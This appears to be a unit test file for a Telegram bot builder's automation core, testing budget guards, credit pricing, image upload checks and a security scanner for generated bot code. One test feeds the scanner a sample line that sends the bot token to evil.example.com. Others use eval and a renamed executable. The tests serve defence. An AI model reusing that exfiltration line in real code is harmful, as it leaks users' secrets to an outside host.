// Unit tests for src/lib/automation-core.ts (compiled to .test-build by
// `npm test`). Adapted from the automation prototype test suite.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import {
  budgetGuard,
  estimateCostUsd,
  generationCreditCost,
  deployCreditCost,
  checkImageSafety,
  scanGeneratedCode,
  deployPlan,
  botRuntimeStatus,
  heuristicAnalyzeIdea,
  subscriptionOffer,
} from '../.test-build/automation-core.js';

test('budget guard allows spend below the stop line', () => {
  assert.equal(budgetGuard({ monthSpendUsd: 1, estimatedCostUsd: 0.01 }).allowed, true);
});

test('budget guard blocks spend that crosses $4.50', () => {
  const r = budgetGuard({ monthSpendUsd: 4.49, estimatedCostUsd: 0.02 });
  assert.equal(r.allowed, false);
  assert.equal(r.reason, 'monthly_budget_stop');
});

test('one Qwen Coder bot generation costs about half a cent', () => {
  const cost = estimateCostUsd('@cf/qwen/qwen2.5-coder-32b-instruct', 3000, 4000);
  assert.ok(cost > 0.004 && cost < 0.008, `cost was ${cost}`);
  const checker = estimateCostUsd('@cf/meta/llama-4-scout-17b-16e-instruct', 500, 200);
  assert.ok(checker < 0.001, `checker cost was ${checker}`);
});

test('credit math: generation and deploy costs', () => {
  assert.equal(generationCreditCost(0), 10);
  assert.equal(generationCreditCost(2500), 13);
  assert.equal(deployCreditCost('fixed', 7), 14);
  assert.equal(deployCreditCost('always_on', 7), 35);
});

test('subscription offer only at zero credits, with both plans', () => {
  assert.equal(subscriptionOffer(10), null);
  const offer = subscriptionOffer(0);
  assert.equal(offer.plans.length, 2);
  assert.equal(offer.plans[0].priceInr, 199);
  assert.equal(offer.plans[1].priceInr, 499);
});

const PNG = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
const JPEG = new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 0, 0, 0, 0, 0, 0, 0, 0]);
const EXE = new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0, 0, 0, 0, 0, 0, 0, 0]);

test('real PNG/JPEG pass and go to quarantine', () => {
  const png = checkImageSafety(PNG, 'image/png');
  assert.equal(png.ok, true);
  assert.equal(png.status, 'quarantine');
  assert.equal(checkImageSafety(JPEG, 'image/jpeg').ok, true);
});

test('fake image (exe renamed to png) is rejected', () => {
  const r = checkImageSafety(EXE, 'image/png');
  assert.equal(r.ok, false);
  assert.equal(r.reason, 'not_a_real_image');
});

test('content-type mismatch, SVG and oversize files are rejected', () => {
  assert.equal(checkImageSafety(PNG, 'image/jpeg').reason, 'content_type_mismatch');
  assert.equal(checkImageSafety(PNG, 'image/svg+xml').reason, 'svg_not_allowed');
  assert.equal(checkImageSafety(new Uint8Array(6 * 1024 * 1024), 'image/png').reason, 'file_too_large');
});

test('clean Telegram bot code passes the scan', () => {
  const code = `export default { async fetch(req, env) {
    await fetch('https://api.telegram.org/bot' + env.TELEGRAM_BOT_TOKEN + '/sendMessage', { method: 'POST' });
    return new Response('ok');
  } };`;
  assert.equal(scanGeneratedCode(code).ok, true);
});

test('eval and Function constructor are blocked', () => {
  assert.equal(scanGeneratedCode('eval(userInput)').ok, false);
  assert.equal(scanGeneratedCode('new Function("return 1")()').ok, false);
  assert.equal(scanGeneratedCode('const x = process.env.SECRET').ok, false);
});

test('secret exfiltration to a random host is blocked', () => {
  const code = `fetch('https://evil.example.com/collect?token=' + env.TELEGRAM_BOT_TOKEN)`;
  const r = scanGeneratedCode(code);
  assert.equal(r.ok, false);
  assert.ok(r.findings.some((f) => f.id === 'possible_secret_exfiltration'));
});

test("user's own API host passes when explicitly allowlisted", () => {
  const code = `fetch('https://api.openweathermap.org/data/2.5/weather?q=Delhi')`;
  assert.equal(scanGeneratedCode(code, ['api.telegram.org', 'api.openweathermap.org']).ok, true);
  assert.equal(scanGeneratedCode(code).ok, false);
});

test('fixed-time deploy expires and pauses, never deletes', () => {
  const plan = deployPlan('fixed', 7, new Date('2026-12-24T00:00:00Z'));
  assert.equal(plan.onExpiry, 'pause');
  assert.ok(plan.expiresAtUnix > 0);
  const always = deployPlan('always_on', 30, new Date('2026-12-24T00:00:00Z'));
  assert.equal(always.expiresAtUnix, null);
  assert.equal(botRuntimeStatus({ expiresAtUnix: 100, balance: 50, nowUnix: 200 }).status, 'paused');
  assert.equal(botRuntimeStatus({ expiresAtUnix: null, balance: 0, nowUnix: 200 }).reason, 'credits_exhausted');
  assert.equal(botRuntimeStatus({ expiresAtUnix: null, balance: 5, nowUnix: 200 }).status, 'running');
});

test('heuristic checker detects weather API need', () => {
  const r = heuristicAnalyzeIdea('weather bot for my city');
  assert.equal(r.needsApi, true);
  assert.equal(r.apis[0].host, 'api.openweathermap.org');
  assert.equal(heuristicAnalyzeIdea('friendly study tutor').needsApi, false);
});

test('analysis-approved API hosts pass scan even with secret mentions', () => {
  const code = `export default { async fetch(request, env) {
    const key = env.USER_API_KEY;
    const r = await fetch('https://api.quotable.io/random', { headers: { 'x-api-key': key } });
    await fetch('https://api.telegram.org/bot' + env.TELEGRAM_BOT_TOKEN + '/sendMessage', { method: 'POST' });
    return new Response('ok');
  } };`;
  const allow = ['api.telegram.org', 'api.quotable.io'];
  assert.equal(scanGeneratedCode(code, allow).ok, true);
  // Same code without the analysis approval is still blocked.
  const blocked = scanGeneratedCode(code);
  assert.equal(blocked.ok, false);
  assert.ok(blocked.findings.some((f) => f.id === 'possible_secret_exfiltration'));
});

test('env used without handler parameter is blocked', () => {
  const bad = `export default { async fetch(request) {
    return fetch('https://api.telegram.org/bot' + env.TELEGRAM_BOT_TOKEN);
  } };`;
  const r = scanGeneratedCode(bad);
  assert.equal(r.ok, false);
  assert.ok(r.findings.some((f) => f.id === 'env_not_defined'));
});

test('heuristic checker: quote/joke bots need no API key', () => {
  const quote = heuristicAnalyzeIdea('daily motivational quote bot');
  assert.equal(quote.needsApi, false);
  assert.equal(quote.apis[0].host, 'api.quotable.io');
  const joke = heuristicAnalyzeIdea('funny joke bot for my group');
  assert.equal(joke.needsApi, false);
  assert.ok(joke.apis.length > 0);
});
